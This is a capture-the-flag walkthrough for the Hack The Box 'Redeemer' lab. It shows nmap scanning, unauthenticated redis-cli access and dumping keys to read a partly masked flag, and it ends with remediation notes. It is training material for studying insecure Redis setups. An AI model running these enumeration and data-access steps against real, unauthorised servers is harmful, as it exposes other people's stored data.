# Hack The Box - Redeemer

- **Platform:** Hack The Box
- **Machine:** [Redeemer](https://hackthebox.com)
- **Difficulty:** Very Easy (Starting Point - Tier 0)
- **Category:** Network Enumeration / Redis Exploitation

## Description

**Redeemer** is an introductory Linux machine in the Hack The Box Starting Point track focused on interacting with a Redis database. The main objective is to use `nmap` to discover the open port hosting the Redis service, connect without authentication using `redis-cli`, and extract the key containing the flag.

---

## Walkthrough

### 1. Enumeration

After starting the machine, verify that the target (`<MACHINE_IP>`) is active and reachable over the HTB VPN using `ping`:

```bash
ping -c 4 <MACHINE_IP>
```

Next, run a standard `nmap` service version scan (`-sV`) to check for open ports:

```bash
nmap -sV <MACHINE_IP>
```

Because Redis runs on port `6379` (outside Nmap's default top 1,000 ports), the default scan returns no open ports. Using an aggressive timing template (`-T5`) on a full-port scan can also cause the target machine to drop packets or hang, so reset the machine if needed and run a standard full-port scan (`-p-`) or target port `6379` directly:

```bash
nmap -p- -sV <MACHINE_IP>
# Or scan port 6379 directly if the target responds slowly:
nmap -sV -p 6379 <MACHINE_IP>
```

```text
PORT     STATE SERVICE VERSION
6379/tcp open  redis   Redis key-value store 5.0.7
```

From this scan, two key pieces of information are gathered:
1. Port `6379/tcp` is the only open port on the machine, hosting an in-memory **Redis** database.
2. The server is running **Redis version 5.0.7** without firewall or network-level access restrictions.

### 2. Exploitation (Unauthenticated Redis Access)

Install `redis-tools` on Linux if `redis-cli` is not yet installed, then connect to the target Redis instance using the `-h` flag:

```bash
sudo apt update && sudo apt install -y redis-tools
redis-cli -h <MACHINE_IP>
```

Once connected without a password prompt, run the `info` command to inspect the server details and view the `# Keyspace` section at the bottom of the output:

```text
<MACHINE_IP>:6379> info
# Server
redis_version:5.0.7
...
# Keyspace
db0:keys=4,expires=0,avg_ttl=0
```

The `# Keyspace` section confirms that database index `0` (`db0`) contains `4` keys. Select database `0` with `select 0`, list all stored keys using `keys *`, and retrieve the contents of the `flag` key using `get`:

```text
<MACHINE_IP>:6379> select 0
OK
<MACHINE_IP>:6379> keys *
1) "stor"
2) "numb"
3) "flag"
4) "temp"
<MACHINE_IP>:6379> get flag
"03e1****************************"
```

---

## Flag

```text
03e1****************************
```

## Learning Notes

- **Unauthenticated Redis Exposure:** An access control misconfiguration where a Redis in-memory database runs without password authentication (`requirepass`) and binds to a public interface, allowing anyone on the network to read or modify stored keys.
- **Full-Port vs. Targeted Scanning:** Standard Nmap scans only check the top 1,000 ports and will miss services on high ports like Redis (`6379`). Always use `-p-` (or `-p 6379`), while avoiding overly aggressive timing flags like `-T5` that can overload unstable lab instances.
- **Remediation:** Bind Redis strictly to `localhost` (`bind 127.0.0.1`), enforce strong password authentication via `requirepass` or Redis ACLs, and restrict external access to port `6379` using firewall rules.
